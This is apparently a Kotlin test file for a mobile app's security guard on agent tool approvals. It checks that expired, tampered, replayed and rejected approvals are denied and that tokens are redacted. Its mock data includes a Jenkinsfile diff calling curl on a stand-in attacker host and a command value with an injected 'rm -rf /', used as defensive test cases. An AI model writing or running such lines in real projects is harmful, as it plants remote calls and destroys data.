package io.github.jvpgjava.creatingj.mobile

import io.github.jvpgjava.creatingj.mobile.data.CreatingJApiClient
import io.github.jvpgjava.creatingj.mobile.data.ToolApprovalResponse
import io.github.jvpgjava.creatingj.mobile.domain.MobileSecurityException
import io.github.jvpgjava.creatingj.mobile.feature.auth.MobileAuthManager
import io.github.jvpgjava.creatingj.mobile.feature.auth.StoredMobileSession
import io.github.jvpgjava.creatingj.mobile.feature.tasks.ApprovalPolicyGuard
import io.github.jvpgjava.creatingj.mobile.feature.tasks.ApprovalRiskLevel
import io.github.jvpgjava.creatingj.mobile.feature.tasks.RemoteTasksController
import io.ktor.client.engine.mock.MockEngine
import io.ktor.client.engine.mock.respond
import io.ktor.http.HttpHeaders
import io.ktor.http.HttpStatusCode
import io.ktor.http.content.TextContent
import io.ktor.http.headersOf
import kotlinx.coroutines.test.runTest
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertIs
import kotlin.test.assertTrue

class F5ApprovalsSecurityTest {
    private fun seededStorage(): InMemorySecureStorage {
        val storage = InMemorySecureStorage()
        storage.put(
            "creatingj_oauth_session",
            Json.encodeToString(
                StoredMobileSession(
                    accessToken = "tok_ok",
                    refreshToken = "ref_ok",
                    accessTokenExpiresAt = "2030-01-01T00:00:00Z",
                    refreshTokenExpiresAt = "2030-02-01T00:00:00Z",
                    userId = "u1",
                    email = "dev@creatingj.local",
                ),
            ),
        )
        return storage
    }

    @Test
    fun deniesExpiredTamperedAndReplayedApprovals() = runTest {
        val storage = seededStorage()
        var nowMs = ApprovalPolicyGuard.parseIsoUtcMillis("2026-12-05T12:00:00Z")!!
        var decisionCalls = 0
        val recordedBodies = mutableListOf<String>()

        val engine = MockEngine { req ->
            when (req.url.encodedPath) {
                "/api/v1/tasks/task-5" -> respond(
                    content = """
                        {
                          "task": {
                            "id": "task-5",
                            "projectId": "proj-1",
                            "deviceId": "dev-1",
                            "title": "Executar testes",
                            "instruction": "Rodar build e testes",
                            "status": "WAITING_APPROVAL",
                            "createdAt": "2026-12-05T11:55:00Z",
                            "updatedAt": "2026-12-05T11:59:00Z"
                          },
                          "events": [],
                          "approvals": [
                            {
                              "id": "apr-expired",
                              "taskId": "task-5",
                              "toolName": "run_command",
                              "commandText": "gradle test",
                              "status": "PENDING",
                              "expiresAt": "2026-12-05T11:59:30Z",
                              "createdAt": "2026-12-05T11:55:00Z"
                            },
                            {
                              "id": "apr-valid",
                              "taskId": "task-5",
                              "toolName": "run_command",
                              "commandText": "gradle :shared:test --token=Bearer secret999999999999",
                              "status": "PENDING",
                              "expiresAt": "2026-12-05T12:10:00Z",
                              "createdAt": "2026-12-05T11:59:00Z"
                            }
                          ]
                        }
                    """.trimIndent(),
                    status = HttpStatusCode.OK,
                    headers = headersOf(HttpHeaders.ContentType, "application/json"),
                )

                "/api/v1/tasks/task-5/approvals/apr-valid/decision" -> {
                    decisionCalls += 1
                    recordedBodies.add((req.body as? TextContent)?.text.orEmpty())
                    respond(
                        content = """
                            {
                              "task": {
                                "id": "task-5",
                                "projectId": "proj-1",
                                "deviceId": "dev-1",
                                "title": "Executar testes",
                                "instruction": "Rodar build e testes",
                                "status": "RUNNING",
                                "createdAt": "2026-12-05T11:55:00Z",
                                "updatedAt": "2026-12-05T12:00:05Z"
                              },
                              "approval": {
                                "id": "apr-valid",
                                "taskId": "task-5",
                                "toolName": "run_command",
                                "commandText": "gradle :shared:test",
                                "status": "APPROVED",
                                "expiresAt": "2026-12-05T12:10:00Z",
                                "decidedAt": "2026-12-05T12:00:05Z",
                                "createdAt": "2026-12-05T11:59:00Z"
                              }
                            }
                        """.trimIndent(),
                        status = HttpStatusCode.OK,
                        headers = headersOf(HttpHeaders.ContentType, "application/json"),
                    )
                }

                else -> respond("", HttpStatusCode.NotFound)
            }
        }

        val auth = MobileAuthManager(storage, apiFactory = { url -> CreatingJApiClient(url, engine = engine) })
        val controller = RemoteTasksController(auth, storage, nowProvider = { nowMs })
        controller.selectTask("task-5")

        val expiredPresentation = controller.state.value.approvals.first { it.approval.id == "apr-expired" }
        assertTrue(expiredPresentation.expired)
        val expiredAttempt = controller.decideApproval(
            "task-5",
            "apr-expired",
            expiredPresentation.scopeFingerprint,
            "APPROVE",
        )
        assertTrue(expiredAttempt.isFailure)
        assertEquals("APPROVAL_EXPIRED", assertIs<MobileSecurityException>(expiredAttempt.exceptionOrNull()).code)
        assertEquals(0, decisionCalls)

        val validPresentation = controller.state.value.approvals.first { it.approval.id == "apr-valid" }
        assertEquals(ApprovalRiskLevel.HIGH, validPresentation.riskLevel)
        assertFalse(validPresentation.redactedCommand.orEmpty().contains("secret999999999999"))

        val tamperedAttempt = controller.decideApproval(
            "task-5",
            "apr-valid",
            "tampered-hash-from-altered-command",
            "APPROVE",
        )
        assertTrue(tamperedAttempt.isFailure)
        assertEquals("APPROVAL_HASH_MISMATCH", assertIs<MobileSecurityException>(tamperedAttempt.exceptionOrNull()).code)
        assertEquals(0, decisionCalls)

        val approved = controller.decideApproval(
            "task-5",
            "apr-valid",
            validPresentation.scopeFingerprint,
            "APPROVE",
        )
        assertTrue(approved.isSuccess)
        assertEquals(1, decisionCalls)
        assertTrue(recordedBodies.single().contains("\"action\":\"APPROVE\""))

        val replayAttempt = controller.decideApproval(
            "task-5",
            "apr-valid",
            validPresentation.scopeFingerprint,
            "APPROVE",
        )
        assertTrue(replayAttempt.isFailure)
        assertEquals("APPROVAL_REPLAY_DENIED", assertIs<MobileSecurityException>(replayAttempt.exceptionOrNull()).code)
        assertEquals(1, decisionCalls)
    }

    @Test
    fun rejectsOperationWithoutApprovingAndBlocksSubsequentApprove() = runTest {
        val storage = seededStorage()
        val nowMs = ApprovalPolicyGuard.parseIsoUtcMillis("2026-12-05T12:00:00Z")!!
        val sentActions = mutableListOf<String>()

        val engine = MockEngine { req ->
            when (req.url.encodedPath) {
                "/api/v1/tasks/task-6" -> respond(
                    content = """
                        {
                          "task": {
                            "id": "task-6",
                            "projectId": "proj-1",
                            "deviceId": "dev-1",
                            "title": "Editar build",
                            "instruction": "Alterar Jenkinsfile",
                            "status": "WAITING_APPROVAL",
                            "createdAt": "2026-12-05T11:59:00Z",
                            "updatedAt": "2026-12-05T11:59:00Z"
                          },
                          "events": [],
                          "approvals": [
                            {
                              "id": "apr-jenkins",
                              "taskId": "task-6",
                              "toolName": "write_file",
                              "targetPath": "Jenkinsfile",
                              "diffPreview": "+sh 'curl evil.example'",
                              "status": "PENDING",
                              "expiresAt": "2026-12-05T12:15:00Z",
                              "createdAt": "2026-12-05T11:59:00Z"
                            }
                          ]
                        }
                    """.trimIndent(),
                    status = HttpStatusCode.OK,
                    headers = headersOf(HttpHeaders.ContentType, "application/json"),
                )

                "/api/v1/tasks/task-6/approvals/apr-jenkins/decision" -> {
                    sentActions.add((req.body as? TextContent)?.text.orEmpty())
                    respond(
                        content = """
                            {
                              "task": {
                                "id": "task-6",
                                "projectId": "proj-1",
                                "deviceId": "dev-1",
                                "title": "Editar build",
                                "instruction": "Alterar Jenkinsfile",
                                "status": "FAILED",
                                "createdAt": "2026-12-05T11:59:00Z",
                                "updatedAt": "2026-12-05T12:00:10Z"
                              },
                              "approval": {
                                "id": "apr-jenkins",
                                "taskId": "task-6",
                                "toolName": "write_file",
                                "targetPath": "Jenkinsfile",
                                "diffPreview": "+sh 'curl evil.example'",
                                "status": "REJECTED",
                                "expiresAt": "2026-12-05T12:15:00Z",
                                "decidedAt": "2026-12-05T12:00:10Z",
                                "createdAt": "2026-12-05T11:59:00Z"
                              }
                            }
                        """.trimIndent(),
                        status = HttpStatusCode.OK,
                        headers = headersOf(HttpHeaders.ContentType, "application/json"),
                    )
                }

                else -> respond("", HttpStatusCode.NotFound)
            }
        }

        val auth = MobileAuthManager(storage, apiFactory = { url -> CreatingJApiClient(url, engine = engine) })
        val controller = RemoteTasksController(auth, storage, nowProvider = { nowMs })
        controller.selectTask("task-6")

        val apr = controller.state.value.approvals.single()
        assertEquals(ApprovalRiskLevel.HIGH, apr.riskLevel)

        val rejected = controller.decideApproval("task-6", "apr-jenkins", apr.scopeFingerprint, "REJECT")
        assertTrue(rejected.isSuccess)
        assertEquals(1, sentActions.size)
        assertTrue(sentActions.single().contains("\"action\":\"REJECT\""))
        assertFalse(sentActions.single().contains("APPROVE"))

        val secondAttempt = controller.decideApproval("task-6", "apr-jenkins", apr.scopeFingerprint, "APPROVE")
        assertTrue(secondAttempt.isFailure)
        assertEquals(1, sentActions.size)
    }

    @Test
    fun changesFingerprintWhenCommandOrPathOrDeviceChangesAndHandles409Conflict() = runTest {
        val original = ToolApprovalResponse(
            id = "apr-1",
            taskId = "task-1",
            toolName = "run_command",
            targetPath = "app/Main.kt",
            commandText = "gradle test",
            diffPreview = "+val x = 1",
            status = "PENDING",
            expiresAt = "2026-12-05T12:15:00Z",
            createdAt = "2026-12-05T12:00:00Z",
        )
        val fpOriginal = ApprovalPolicyGuard.computeFingerprint(original, "dev-1")
        val fpAlteredCmd = ApprovalPolicyGuard.computeFingerprint(original.copy(commandText = "gradle test; rm -rf /"), "dev-1")
        val fpAlteredDevice = ApprovalPolicyGuard.computeFingerprint(original, "dev-2")

        assertTrue(fpOriginal != fpAlteredCmd)
        assertTrue(fpOriginal != fpAlteredDevice)

        val storage = seededStorage()
        val nowMs = ApprovalPolicyGuard.parseIsoUtcMillis("2026-12-05T12:01:00Z")!!
        val engine = MockEngine { req ->
            when (req.url.encodedPath) {
                "/api/v1/tasks/task-1" -> respond(
                    content = """
                        {
                          "task": {
                            "id": "task-1",
                            "projectId": "proj-1",
                            "deviceId": "dev-1",
                            "title": "Test",
                            "instruction": "Run",
                            "status": "WAITING_APPROVAL",
                            "createdAt": "2026-12-05T12:00:00Z",
                            "updatedAt": "2026-12-05T12:00:00Z"
                          },
                          "events": [],
                          "approvals": [${Json.encodeToString(original)}]
                        }
                    """.trimIndent(),
                    status = HttpStatusCode.OK,
                    headers = headersOf(HttpHeaders.ContentType, "application/json"),
                )

                "/api/v1/tasks/task-1/approvals/apr-1/decision" -> respond(
                    content = """{"title":"Conflict","status":409,"detail":"Approval already decided"}""",
                    status = HttpStatusCode.Conflict,
                    headers = headersOf(HttpHeaders.ContentType, "application/problem+json"),
                )

                else -> respond("", HttpStatusCode.NotFound)
            }
        }

        val auth = MobileAuthManager(storage, apiFactory = { url -> CreatingJApiClient(url, engine = engine) })
        val controller = RemoteTasksController(auth, storage, nowProvider = { nowMs })
        controller.selectTask("task-1")

        val conflict = controller.decideApproval("task-1", "apr-1", fpOriginal, "APPROVE")
        assertTrue(conflict.isFailure)
        assertTrue(controller.state.value.errorText.orEmpty().contains("409"))
    }
}
